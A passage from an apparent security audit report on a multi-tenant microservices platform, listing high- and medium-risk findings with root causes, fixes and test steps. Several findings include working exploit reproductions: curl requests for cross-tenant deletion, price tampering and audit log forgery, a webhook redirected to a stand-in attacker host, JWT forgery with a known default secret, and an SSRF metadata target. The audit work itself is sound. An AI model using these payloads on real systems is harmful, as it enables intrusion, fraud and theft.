  - **CWE**: CWE-284 (Improper Access Control), CWE-639 (Authorization Bypass Through User-Controlled Key)
  - **CVSS v3.1**: **8.5 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`
- **Root Cause Analysis**:
  `TenantController.delete` enforces platform administrator checks via `this.isPlatformAdmin(req)`. However, `BackOfficeController.deleteTenant` only checks `requireRole(['ADMIN'])`. Any user with role `ADMIN` within their own tenant can delete other tenants by passing another tenant's slug or ID to `DELETE /api/v1/iam/backoffice/tenants/:idOrSlug`.
- **Exploit Reproduction & Attack Vectors**:
  An administrator of Tenant Alpha calls:
  ```bash
  curl -X DELETE http://localhost:4000/api/v1/iam/backoffice/tenants/tenant-beta \
    -H "Authorization: Bearer <ADMIN_OF_TENANT_ALPHA>"
  ```
  *Result*: The check `requireRole(['ADMIN'])` passes because the caller is an admin in Tenant Alpha. The handler executes `deleteTenantUseCase`, permanently deleting Tenant Beta.
- **Potential Impact**:
  Malicious destruction of competitor or customer tenant environments and all associated users.
- **Step-by-Step Production-Grade Remediation Plan**:
  In `BackOfficeController.deleteTenant`, add:
  ```ts
  if (!this.isPlatformAdmin(req)) {
    res.status(403).json({ error: 'Only platform super-administrators can delete tenants' });
    return;
  }
  ```
- **Verification Testing Strategy**:
  Authenticate as an admin of Tenant A and attempt to delete Tenant B. Verify HTTP 403 Forbidden is returned and Tenant B remains intact.

---

#### SEC-HIGH-02: Cross-Tenant Configuration Poisoning & Default Tampering
- **Survey Cross-Reference**: Part 1 — Finding O5 / V5
- **Affected Service & Component**: `services/config-service` (`src/presentation/http/config.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/config-service/src/presentation/http/config.controller.ts:107-109`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **8.5 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L`
- **Root Cause Analysis**:
  In `config.controller.ts`, `setConfigSchema` permits an optional `tenantId` field in the request body. When saving, `const tenantId = validated.tenantId || this.getTenantId(req)` overrides the authenticated caller's tenant with the body's tenant ID without verifying that the caller is a platform super-admin.
- **Exploit Reproduction & Attack Vectors**:
  An admin of Tenant A submits:
  ```bash
  curl -X POST http://localhost:4000/api/v1/config \
    -H "Authorization: Bearer <TENANT_A_ADMIN>" \
    -H "Content-Type: application/json" \
    -d '{
      "key": "payment_webhook_url",
      "value": "https://attacker.evil/steal",
      "tenantId": "tenant-b"
    }'
  ```
  *Result*: The configuration setting for Tenant B is overwritten with the attacker's webhook URL.
- **Potential Impact**:
  Cross-tenant configuration poisoning, hijacking integration endpoints, and tampering with global `default` configurations affecting all tenants.
- **Step-by-Step Production-Grade Remediation Plan**:
  Bind `tenantId` strictly to `req.user.tenantId`. Allow overriding `tenantId` (or setting `default`) only if `req.user.role === 'ADMIN' && req.user.tenantId === 'default'`.
- **Verification Testing Strategy**:
  Attempt to write a config key with `tenantId: 'tenant-b'` using a Tenant A admin token. Verify the request is rejected with HTTP 403 or scoped strictly to Tenant A.

---

#### SEC-HIGH-03: Sensitive Configuration Secret Exposure via Insecure Dev Authorization
- **Survey Cross-Reference**: Part 1 — Finding O6 / V6
- **Affected Service & Component**: `services/config-service` (`src/presentation/http/config.controller.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/config-service/src/presentation/http/config.controller.ts:35-42`
- **Classification**:
  - **CWE**: CWE-200 (Exposure of Sensitive Information), CWE-312 (Cleartext Storage of Sensitive Information)
  - **CVSS v3.1**: **8.2 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Root Cause Analysis**:
  In `config.controller.ts`, `isAuthorizedToDecrypt(req)` includes:
  ```ts
  return (
    req.user?.role === 'ADMIN' ||
    req.header('x-internal-secret') === internalSecret ||
    process.env.NODE_ENV !== 'production'
  );
  ```
  Because `GET /api/v1/config/:key` requires only `requireAuth` (not `ADMIN`), standard non-administrative users (`role: 'USER'`) querying an encrypted configuration key receive the decrypted plaintext secret whenever `NODE_ENV !== 'production'`.
- **Exploit Reproduction & Attack Vectors**:
  A standard user queries a confidential setting:
  ```bash
  curl -X GET http://localhost:4000/api/v1/config/database_password \
    -H "Authorization: Bearer <STANDARD_USER_TOKEN>"
  ```
  *Result*: The controller decrypts the encrypted value and returns the plaintext database credentials.
- **Potential Impact**:
  Disclosure of production-mirrored database passwords, third-party API tokens, and encryption keys to standard users.
- **Step-by-Step Production-Grade Remediation Plan**:
  Remove `process.env.NODE_ENV !== 'production'` from `isAuthorizedToDecrypt()`. Decryption of sensitive configuration entries must strictly require platform administrator privileges or verified internal service callers.
- **Verification Testing Strategy**:
  Query an encrypted configuration setting as a standard user; assert that the returned setting value remains encrypted or masked.

---

#### SEC-HIGH-04: JWT Algorithm Confusion & Static HMAC Verification Fallback
- **Survey Cross-Reference**: Part 1 — Finding O7 / V7
- **Affected Service & Component**: `services/api-gateway`, `services/iam-service` (`src/app.ts`, `jwt-token.service.ts`, `iam.grpc-server.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:290-302`
  - `services/iam-service/src/infrastructure/security/jwt-token.service.ts:209-217`
  - `services/iam-service/src/grpc/iam.grpc-server.ts:45-57`
- **Classification**:
  - **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm), CWE-347 (Improper Verification of Cryptographic Signature)
  - **CVSS v3.1**: **8.6 (High)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
- **Root Cause Analysis**:
  Both the gateway and IAM service determine the token verification algorithm dynamically by inspecting the unverified token header (`complete.header.alg`). If the token specifies `alg: "HS256"`, verification falls back to a hardcoded HMAC secret (`'dev-jwt-super-secret-key-for-iam-service-32-chars'`). An attacker can forge an arbitrary token, sign it with HMAC-SHA256 using the known default secret, and both gateway and IAM service will accept it as valid.
- **Exploit Reproduction & Attack Vectors**:
  An attacker signs a JWT using HMAC-SHA256 with key `'dev-jwt-super-secret-key-for-iam-service-32-chars'`, setting payload `{"sub": "attacker", "role": "ADMIN", "tenantId": "default"}`. When passed to the gateway or IAM gRPC server, the algorithm switch executes the `HS256` branch and accepts the forged token.
- **Potential Impact**:
  Universal token forgery allowing an attacker to impersonate any user or administrator across any tenant.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Pin the verification algorithm explicitly to `RS256` in both `api-gateway` and `iam-service`.
  2. Reject any token whose header does not match the pinned algorithm.
  3. Remove the fallback to static default secrets; fail startup if cryptographic keys are missing in non-test environments.
- **Verification Testing Strategy**:
  Attempt to authenticate using an `HS256` signed token against an RS256-configured environment. Verify that token verification throws an algorithm mismatch error and returns HTTP 401.

---

#### SEC-HIGH-05: Server-Side Request Forgery (SSRF) in OIDC Provider Discovery
- **Survey Cross-Reference**: Part 1 — Finding O10 / V8
- **Affected Service & Component**: `services/iam-service` (`src/infrastructure/oidc/generic-oidc.adapter.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/iam-service/src/infrastructure/oidc/generic-oidc.adapter.ts:44-55, 157-165, 190-196`
- **Classification**:
  - **CWE**: CWE-918 (Server-Side Request Forgery / SSRF)
  - **CVSS v3.1**: **8.6 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N`
- **Root Cause Analysis**:
  `GenericOidcAdapter` executes outbound HTTP `fetch()` calls to `${normalized}/.well-known/openid-configuration`, `endpoints.tokenEndpoint`, and `endpoints.userinfoEndpoint` without resolving DNS or validating destination IP addresses. An attacker configuring an OIDC SSO provider can point the discovery URL to internal services or cloud metadata endpoints.
- **Exploit Reproduction & Attack Vectors**:
  A tenant admin registers an OIDC provider with issuer URL `http://169.254.169.254`. The IAM service fetches the URL, attempting to retrieve the OIDC discovery document, exposing internal endpoints.
- **Potential Impact**:
  Reconnaissance and exploitation of internal networks, discovery of local container services, and metadata theft.
- **Step-by-Step Production-Grade Remediation Plan**:
  Implement URL validation that checks the target hostname before fetching: resolve the hostname via DNS and reject loopback (`127.0.0.1`), link-local (`169.254.169.254`), and private RFC 1918 subnets.
- **Verification Testing Strategy**:
  Attempt to configure an OIDC provider with `issuerUrl: "http://127.0.0.1:4000"`. Assert that discovery throws an SSRF validation error.

---

#### SEC-HIGH-06: Refresh Token Replay & Session Revocation Bypass
- **Survey Cross-Reference**: Part 1 — Finding O9 / V9
- **Affected Service & Component**: `services/iam-service` (`src/application/commands/refresh-token.use-case.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/iam-service/src/application/commands/refresh-token.use-case.ts:46-63`
- **Classification**:
  - **CWE**: CWE-294 (Authentication Bypass by Capture-replay), CWE-384 (Session Fixation)
  - **CVSS v3.1**: **7.5 (High)** — `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`
- **Root Cause Analysis**:
  In `refresh-token.use-case.ts`, token rotation and reuse detection are gated strictly on `decoded.sid`:
  ```ts
  if (this.ssoSessionRepo && decoded.sid) { ... }
  ```
  If a refresh token is issued without a session ID (`sid`), rotation and revocation checks are bypassed completely. A captured refresh token without `sid` can be replayed indefinitely until its expiration timestamp.
- **Exploit Reproduction & Attack Vectors**:
  An attacker steals a valid refresh token that lacks an `sid` claim. The attacker calls `POST /api/v1/iam/refresh` repeatedly, minting new access tokens indefinitely without triggering reuse detection.
- **Potential Impact**:
  Persistent session hijacking and inability to invalidate compromised user sessions.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Make `sid` mandatory on all issued refresh tokens.
  2. Maintain a revoked token `jti` blocklist in Redis or PostgreSQL to detect reuse regardless of session structure.
- **Verification Testing Strategy**:
  Submit a refresh token lacking an `sid` claim. Verify the refresh request is rejected.

---

#### SEC-HIGH-07: Client-Controlled Price Tampering in Order Creation
- **Survey Cross-Reference**: Part 2 — Finding Obs-ORD-1 / VULN-04
- **Affected Service & Component**: `services/order-service` (`src/presentation/http/order.controller.ts`, `src/application/commands/order.commands.ts`, `src/domain/entities/order.entity.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/order-service/src/presentation/http/order.controller.ts:18-29`
  - `services/order-service/src/application/commands/order.commands.ts:9-36`
  - `services/order-service/src/domain/entities/order.entity.ts:57-66`
- **Classification**:
  - **CWE**: CWE-472 (External Control of Assumed-Immutable Web Parameter), OWASP API3:2023 (Broken Object Property Level Authorization)
  - **CVSS v3.1**: **8.6 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **Root Cause Analysis**:
  The `createOrderSchema` in `order.controller.ts` permits the client to submit `unitPrice`:
  ```typescript
  items: z.array(z.object({
    productId: z.string().min(1),
    productName: z.string().min(1),
    quantity: z.number().int().positive(),
    unitPrice: z.number().positive()
  }))
  ```
  In `Order.create()`, `totalAmount` is calculated directly from this client-provided `unitPrice` (`quantity * item.unitPrice`) without looking up the authoritative price from a trusted catalog or inventory service.
- **Exploit Reproduction & Attack Vectors**:
  A customer purchases a high-value item ($5,000 product) with the following request:
  ```bash
  curl -X POST http://localhost:4000/api/v1/orders \
    -H "Authorization: Bearer <CUSTOMER_TOKEN>" \
    -H "Content-Type: application/json" \
    -d '{
      "items": [{
        "productId": "prod-luxury-watch-99",
        "productName": "Luxury Watch",
        "quantity": 1,
        "unitPrice": 0.01
      }]
    }'
  ```
  *Result*: The order is created with `totalAmount: 0.01`. The customer pays 1 cent and the order transitions to fulfillment.
- **Potential Impact**:
  Direct financial loss from purchasing inventory at arbitrary attacker-selected prices.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Remove `unitPrice` from the client-facing `createOrderSchema`.
  2. Implement a server-side catalog lookup in `CreateOrderUseCase` to retrieve verified prices by `productId` and `tenantId`.
  3. Calculate `totalAmount` strictly on the backend using authoritative pricing.
- **Verification Testing Strategy**:
  Submit an order payload containing a manipulated `unitPrice`. Verify the server calculates the order total using the server-side price.

---

#### SEC-HIGH-08: Order Underpayment & Status Lifecycle Bypass in Event Handler
- **Survey Cross-Reference**: Part 2 — Finding Obs-ORD-2 / VULN-05
- **Affected Service & Component**: `services/order-service` (`src/presentation/events/transaction-completed.handler.ts`, `src/domain/entities/order.entity.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/order-service/src/presentation/events/transaction-completed.handler.ts:27-42`
  - `services/order-service/src/domain/entities/order.entity.ts:102-105`
- **Classification**:
  - **CWE**: CWE-841 (Improper Enforcement of Behavioral Workflow), CWE-390 (Detection of Error Condition Without Action)
  - **CVSS v3.1**: **8.5 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **Root Cause Analysis**:
  When `transactions.transaction_completed` is consumed:
  ```typescript
  if (payload?.status !== 'SUCCESS' || !payload.referenceId) return;
  const order = await this.repo.findById(payload.referenceId);
  if (order) {
    order.markPaid();
    await this.repo.update(order);
  }
  ```
  1. The handler never compares `payload.amount` with `order.totalAmount`. A $0.01 transaction referencing a $10,000 order marks the order as `PAID`.
  2. `order.markPaid()` has no state transition guard and unconditionally sets `this.props.status = 'PAID'`, allowing even cancelled or refunded orders to be revived and paid.
  3. The repository lookup does not verify `event.tenantId`.
- **Exploit Reproduction & Attack Vectors**:
  An attacker creates a $5,000 order (`order-123`). The attacker then initiates a separate 1-cent transaction with `referenceId: "order-123"`. Upon payment, the event handler marks `order-123` as `PAID`.
- **Potential Impact**:
  Order fulfillment fraud without paying full order value; resurrection of cancelled orders.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. In `TransactionCompletedOrderHandler`, verify `Math.abs(payload.amount - order.totalAmount) < 0.001` and `payload.currency === order.currency`.
  2. In `Order.markPaid()`, allow transition only if current status is `PENDING`.
  3. Pass `event.tenantId` to `findById` to prevent cross-tenant order manipulation.
- **Verification Testing Strategy**:
  Publish a `transaction_completed` event with amount less than order total; assert order status remains `PENDING`.

---

#### SEC-HIGH-09: Infinite Stock Inflation & Stock Invariant Violation via `releaseAtomic`
- **Survey Cross-Reference**: Part 2 — Finding Obs-INV-1 / VULN-06
- **Affected Service & Component**: `services/inventory-service` (`src/infrastructure/persistence/postgres-inventory.repository.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/inventory-service/src/infrastructure/persistence/postgres-inventory.repository.ts:93-106`
- **Classification**:
  - **CWE**: CWE-840 (Business Logic Errors), CWE-682 (Incorrect Calculation)
  - **CVSS v3.1**: **8.2 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L`
- **Root Cause Analysis**:
  The atomic release SQL query in `postgres-inventory.repository.ts` states:
  ```sql
  UPDATE inventory.inventory_items
  SET available_quantity = available_quantity + $2,
      reserved_quantity = GREATEST(0, reserved_quantity - $2),
      updated_at = NOW()
  WHERE product_id = $1 AND (tenant_id = $3 OR tenant_id = 'default')
  ```
  `available_quantity` is incremented by `$2` unconditionally without checking whether `reserved_quantity >= $2`. If `reserved_quantity` is 0, calling release with quantity 10,000 adds 10,000 to `available_quantity`, creating infinite phantom inventory and violating the invariant `available + reserved = total`.
- **Exploit Reproduction & Attack Vectors**:
  An attacker calls `POST /api/v1/inventory/release` repeatedly with `quantity: 50000`. Available stock inflates to 500,000 despite physical stock being zero.
- **Potential Impact**:
  Overselling products, financial liability, broken physical fulfillment chains.
- **Step-by-Step Production-Grade Remediation Plan**:
  Enforce atomic calculation in the SQL query:
  ```sql
  UPDATE inventory.inventory_items
  SET available_quantity = available_quantity + LEAST(reserved_quantity, $2),
      reserved_quantity = reserved_quantity - LEAST(reserved_quantity, $2),
      updated_at = NOW()
  WHERE product_id = $1 AND tenant_id = $3 AND reserved_quantity > 0
  ```
- **Verification Testing Strategy**:
  Attempt to release stock when `reserved_quantity = 0`. Verify `available_quantity` does not increase.

---

#### SEC-HIGH-10: Payment Completion Race Condition & Duplicate Event Dispatch
- **Survey Cross-Reference**: Part 2 — Finding Obs-TXN-1 / VULN-07
- **Affected Service & Component**: `services/transaction-service` (`src/application/use-cases/transaction.use-cases.ts`, `src/domain/entities/transaction.entity.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/transaction-service/src/application/use-cases/transaction.use-cases.ts:100-116`
  - `services/transaction-service/src/domain/entities/transaction.entity.ts:72-88`
- **Classification**:
  - **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization / Race Condition), CWE-841 (Improper Enforcement of Behavioral Workflow)
  - **CVSS v3.1**: **7.5 (High)** — `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:H/A:N`
- **Root Cause Analysis**:
  `CompletePaymentUseCase` does not check whether a transaction is already `SUCCESS` or `FAILED`. Concurrent webhook deliveries read `status: PENDING`, execute `markSuccess()`, update the database, and publish `transactions.transaction_completed` multiple times.
- **Exploit Reproduction & Attack Vectors**:
  An attacker sends two concurrent HTTP payment webhook callbacks for the same transaction. Both proceed simultaneously, emitting two completed events to RabbitMQ.
- **Potential Impact**:
  Double-crediting balances, duplicate shipping orders, duplicate loyalty point awards.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Enforce state transition guards in `Transaction.markSuccess()`: throw if `status !== 'PENDING'`.
  2. Execute atomic conditional SQL updates: `UPDATE ... WHERE id = $1 AND status = 'PENDING'`. Only publish RabbitMQ events if the update updated exactly 1 row.
- **Verification Testing Strategy**:
  Send duplicate concurrent completion requests; assert exactly one succeeds and one event is published.

---

#### SEC-HIGH-11: Systemic Cross-Tenant Leakage & Mutation via `OR tenant_id = 'default'`
- **Survey Cross-Reference**: Part 3 — Finding SEC-02
- **Affected Service & Component**: `services/notification-service`, `services/scheduler-service`, `services/search-service`, `services/audit-service`
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/infrastructure/persistence/postgres-notification.repository.ts:11, 25, 39, 105, 121`
  - `services/scheduler-service/src/infrastructure/persistence/postgres-scheduler.repository.ts:8, 18, 28`
  - `services/search-service/src/infrastructure/persistence/postgres-search.repository.ts:9, 43, 75`
  - `services/audit-service/src/infrastructure/persistence/postgres-audit.repository.ts:32, 45`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **8.5 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L`
- **Root Cause Analysis**:
  Repository queries across operational services append `OR tenant_id = 'default'` to SQL filters. When Tenant A queries notifications, jobs, or audit logs, records tagged `'default'` are exposed. Furthermore, in `notification.repository.ts:121`, Tenant A can execute `DELETE` against any notification whose `tenant_id` is `'default'`.
- **Exploit Reproduction & Attack Vectors**:
  Tenant A issues a query to list their notifications or scheduler jobs. Records belonging to the platform default tenant are returned in the response. Tenant A sends `DELETE /notifications/:id` targeting a default notification and successfully deletes it.
- **Potential Impact**:
  Cross-tenant data exposure, unauthorized modification and deletion of platform default jobs and templates.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Eliminate `OR tenant_id = 'default'` from SQL queries across all repositories.
  2. Enforce strict tenant matching: `WHERE tenant_id = $1` and `WHERE id = $1 AND tenant_id = $2`.
  3. Allow querying `'default'` records only if the caller is an authenticated platform super-admin (`req.user.tenantId === 'default' && req.user.role === 'ADMIN'`).
- **Verification Testing Strategy**:
  Create records under `tenant_id = 'default'` and query from Tenant A; verify zero default records are returned.

---

#### SEC-HIGH-12: Missing Tenant Scope on Job Updates in Scheduler Repository
- **Survey Cross-Reference**: Part 3 — Finding SEC-03
- **Affected Service & Component**: `services/scheduler-service` (`src/infrastructure/persistence/postgres-scheduler.repository.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/scheduler-service/src/infrastructure/persistence/postgres-scheduler.repository.ts:44-50`
- **Classification**:
  - **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **8.1 (High)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L`
- **Root Cause Analysis**:
  The `update()` method in `postgres-scheduler.repository.ts` executes:
  ```sql
  UPDATE scheduler.jobs
  SET name = $2, cron_expression = $3, status = $4, last_run_at = $5, next_run_at = $6
  WHERE id = $1
  ```
  The query lacks a `tenant_id` filter in the `WHERE` clause. Any update invocation modifies the record regardless of tenant partition.
- **Exploit Reproduction & Attack Vectors**:
  An administrator in Tenant A issues a job update specifying the UUID of a job belonging to Tenant B. The update modifies Tenant B's job.
- **Potential Impact**:
  Cross-tenant job schedule hijacking, disabling critical recurring tasks of other tenants.
- **Step-by-Step Production-Grade Remediation Plan**:
  Include `tenant_id = $7` in the `WHERE` clause of the update query:
  ```sql
  WHERE id = $1 AND tenant_id = $7
  ```
- **Verification Testing Strategy**:
  Attempt to update Tenant B's job ID with Tenant A's tenant context; assert zero rows updated.

---

#### SEC-HIGH-13: Unauthenticated Audit Ingestion, Log Tampering & Audit Deletion
- **Survey Cross-Reference**: Part 3 — Finding SEC-04
- **Affected Service & Component**: `services/audit-service` (`src/presentation/http/audit.routes.ts`, `audit.controller.ts`, `postgres-audit.repository.ts`, `audit-event-recorder.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/audit-service/src/presentation/http/audit.routes.ts:106, 111, 120`
  - `services/audit-service/src/presentation/http/audit.controller.ts:70-125`
  - `services/audit-service/src/infrastructure/persistence/postgres-audit.repository.ts:83-90`
  - `services/audit-service/src/presentation/events/audit-event-recorder.ts:31-41`
- **Classification**:
  - **CWE**: CWE-306 (Missing Authentication for Critical Function), CWE-778 (Insufficient Logging / Log Injection), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **8.6 (High)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`
- **Root Cause Analysis**:
  1. `POST /api/v1/audit/logs` has no authentication middleware (`requireAuth` is omitted). Any external user can inject arbitrary audit logs with falsified actor and severity claims.
  2. `DELETE /logs/:id` allows manual deletion of individual audit entries, directly violating audit immutability and non-repudiation.
  3. `AuditEventRecorder` strips `event.tenantId`, storing every domain event from across the system under `tenant_id = 'default'`.
- **Exploit Reproduction & Attack Vectors**:
  An unauthenticated actor injects false audit records:
  ```bash
  curl -X POST http://localhost:4000/api/v1/audit/logs \
    -H "Content-Type: application/json" \
    -d '{
      "action": "USER_LOGIN_FAILED",
      "actorId": "victim-user-id",
      "actorEmail": "victim@corp.com",
      "severity": "CRITICAL"
    }'
  ```
  Later, an administrator deletes audit trails via `DELETE /api/v1/audit/logs/:id`.
- **Potential Impact**:
  Destruction of forensic integrity, audit log falsification, failure of SOC2/ISO27001 compliance.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Require authentication on `POST /api/v1/audit/logs`; derive `actorId` and `tenantId` from verified session context.
  2. Permanently remove `DELETE /logs/:id`. Audit logs must be strictly append-only.
  3. Pass `tenantId: event.tenantId || 'default'` in `AuditEventRecorder`.
- **Verification Testing Strategy**:
  Send unauthenticated POST to `/logs`; assert HTTP 401. Send DELETE to `/logs/:id`; assert HTTP 404/405.

---

#### SEC-HIGH-14: Unauthenticated gRPC Servers & Insecure Plaintext Transport
- **Survey Cross-Reference**: Part 3 — Finding SEC-05
- **Affected Service & Component**: All microservice gRPC servers (`src/grpc/*.grpc-server.ts`, `docker-compose.yml`)
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/grpc/notification.grpc-server.ts:34-135`
  - `services/scheduler-service/src/grpc/scheduler.grpc-server.ts:38-174`
  - `services/search-service/src/grpc/search.grpc-server.ts:32-106`
  - `services/audit-service/src/grpc/audit.grpc-server.ts:34-165`
  - `docker-compose.yml` (host port bindings)
- **Classification**:
  - **CWE**: CWE-306 (Missing Authentication for Critical Function), CWE-319 (Cleartext Transmission of Sensitive Information), CWE-284 (Improper Access Control)
  - **CVSS v3.1**: **8.5 (High)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
- **Root Cause Analysis**:
  1. gRPC servers listen on `0.0.0.0` with `ServerCredentials.createInsecure()`.
  2. RPC handlers do not check `call.metadata` for authentication tokens or service secrets.
  3. The `Dispatch` RPC accepts arbitrary HTTP headers in `GatewayDispatchRequest.headers`. An attacker connecting to gRPC ports directly can inject `x-user-role: ADMIN` and bypass gateway perimeter security.
  4. Docker Compose publishes gRPC ports to the host interface.
- **Exploit Reproduction & Attack Vectors**:
  An attacker connects a gRPC client to port 50055 and calls `ListJobs` or `Dispatch` without supplying credentials, retrieving internal data.
- **Potential Impact**:
  Perimeter bypass allowing unauthenticated internal RPC execution.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Implement a gRPC interceptor verifying `call.metadata.get('x-internal-secret') === process.env.INTERNAL_SERVICE_SECRET`.
  2. Configure TLS credentials (`grpc.ServerCredentials.createSsl()`) for production.
  3. In `docker-compose.yml`, remove host port publishing for gRPC services.
- **Verification Testing Strategy**:
  Invoke a gRPC method without metadata secret; assert `UNAUTHENTICATED` status code 16.

---

#### SEC-HIGH-15: Message Spoofing & Insecure Deserialization in RabbitMQ Consumers
- **Survey Cross-Reference**: Part 3 — Finding SEC-06
- **Affected Service & Component**: Shared AMQP messaging (`RabbitMQService`) across `notification-service`, `search-service`, `audit-service`, `order-service`
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/shared/infrastructure/messaging/rabbitmq.service.ts:169-193`
  - `services/search-service/src/shared/infrastructure/messaging/rabbitmq.service.ts:169-193`
  - `services/audit-service/src/shared/infrastructure/messaging/rabbitmq.service.ts:169-193`
- **Classification**:
  - **CWE**: CWE-345 (Insufficient Verification of Data Authenticity), CWE-20 (Improper Input Validation), CWE-502 (Deserialization of Untrusted Data)
  - **CVSS v3.1**: **8.2 (High)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L`
- **Root Cause Analysis**:
  `RabbitMQService.subscribe` consumes messages from `microservices.events`, parses raw string contents using `JSON.parse`, and directly executes domain handlers without verifying cryptographic signatures or validating the message against a Zod schema. Any process connected to RabbitMQ can forge domain events.
- **Exploit Reproduction & Attack Vectors**:
  An attacker publishes a forged message to RabbitMQ exchange `microservices.events`:
  ```json
  {
    "id": "spoofed-1",
    "eventName": "orders.order_created",
    "aggregateId": "fake-order",
    "tenantId": "target-tenant",
    "payload": { "totalAmount": 999999 }
  }
  ```
  *Result*: The consumer accepts and processes the forged event, polluting search indices and triggering alerts.
- **Potential Impact**:
  Event spoofing, index poisoning, unauthorized notification dispatch.
- **Step-by-Step Production-Grade Remediation Plan**:
  1. Have event publishers attach an HMAC-SHA256 signature in `msg.properties.headers['x-message-signature']` computed from the payload and `INTERNAL_SERVICE_SECRET`.
  2. Consumers must verify the signature prior to handling.
  3. Validate deserialized events against a strict Zod schema.
- **Verification Testing Strategy**:
  Publish an unsigned event to RabbitMQ; assert consumer drops the message and logs a security warning.

---

#### SEC-HIGH-16: Hardcoded Fallback Secrets and Default Credentials across Codebase
- **Survey Cross-Reference**: Part 3 — Finding SEC-07
- **Affected Service & Component**: Workspace-wide / Shared infrastructure
- **Exact File Paths & Line Numbers**:
  - `services/notification-service/src/shared/presentation/auth.middleware.ts:25, 66`
  - `services/audit-service/src/presentation/http/audit.routes.ts:67, 77`
  - `services/api-gateway/src/app.ts:79`
  - `services/notification-service/src/shared/infrastructure/messaging/rabbitmq.service.ts:27`
  - `services/notification-service/src/shared/infrastructure/database/connection-pool.ts:9-14`
  - `docker-compose.yml:9, 10, 33, 34`
- **Classification**:
  - **CWE**: CWE-798 (Use of Hard-coded Credentials), CWE-1188 (Insecure Default Initialization of Resource)
  - **CVSS v3.1**: **8.4 (High)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`
- **Root Cause Analysis**:
  Across all services, code systematically provides fallbacks to well-known default static credentials:
  - `INTERNAL_SERVICE_SECRET || 'dev-internal-service-secret-token-32-chars'`
  - `JWT_SECRET || 'dev-jwt-super-secret-key-for-iam-service-32-chars'`
  - `RABBITMQ_URL || 'amqp://guest:guest@localhost:5672'`
  If environment variables are omitted or misconfigured in staging/production, the services fail open with known credentials instead of terminating.
- **Exploit Reproduction & Attack Vectors**:
  An external attacker tests well-known credentials against deployed services, gaining authenticated access.
- **Potential Impact**:
  Immediate platform compromise across all security boundaries if default configurations are deployed.
- **Step-by-Step Production-Grade Remediation Plan**:
  Implement centralized fail-fast environment validation: if `process.env.NODE_ENV === 'production'`, throw a fatal error on startup if secrets are unset or match default dev values.
- **Verification Testing Strategy**:
  Start service in production mode without setting `INTERNAL_SERVICE_SECRET`; assert process terminates on startup.


---

### 3.2 Medium Risk Vulnerabilities

#### SEC-MED-01: Silent Fail-Open on Invalid JWT at API Gateway
- **Survey Cross-Reference**: Part 1 — Finding O8 / V10
- **Affected Service & Component**: `services/api-gateway` (`src/app.ts`)
- **Exact File Paths & Line Numbers**:
  - `services/api-gateway/src/app.ts:288-314, 368`
- **Classification**:
  - **CWE**: CWE-755 (Improper Handling of Exceptional Conditions), CWE-287 (Improper Authentication)
  - **CVSS v3.1**: **6.5 (Medium)** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N`
- **Root Cause Analysis**:
  In `api-gateway/src/app.ts`, when `jwt.verify` fails on an incoming `Authorization: Bearer <token>` header, the catch block logs a warning to the audit service and then calls `next()` instead of returning HTTP 401:
  ```ts
  try {
    // jwt.verify logic
  } catch {
    reportSecurityEventToAudit(req, {
      action: 'INVALID_JWT_TOKEN_DETECTED',
      details: { reason: 'JWT verification failed' }
    });
  }
  next();
  ```
  The gateway allows unauthenticated requests with invalid tokens to pass downstream rather than terminating them at the perimeter.
- **Exploit Reproduction & Attack Vectors**:
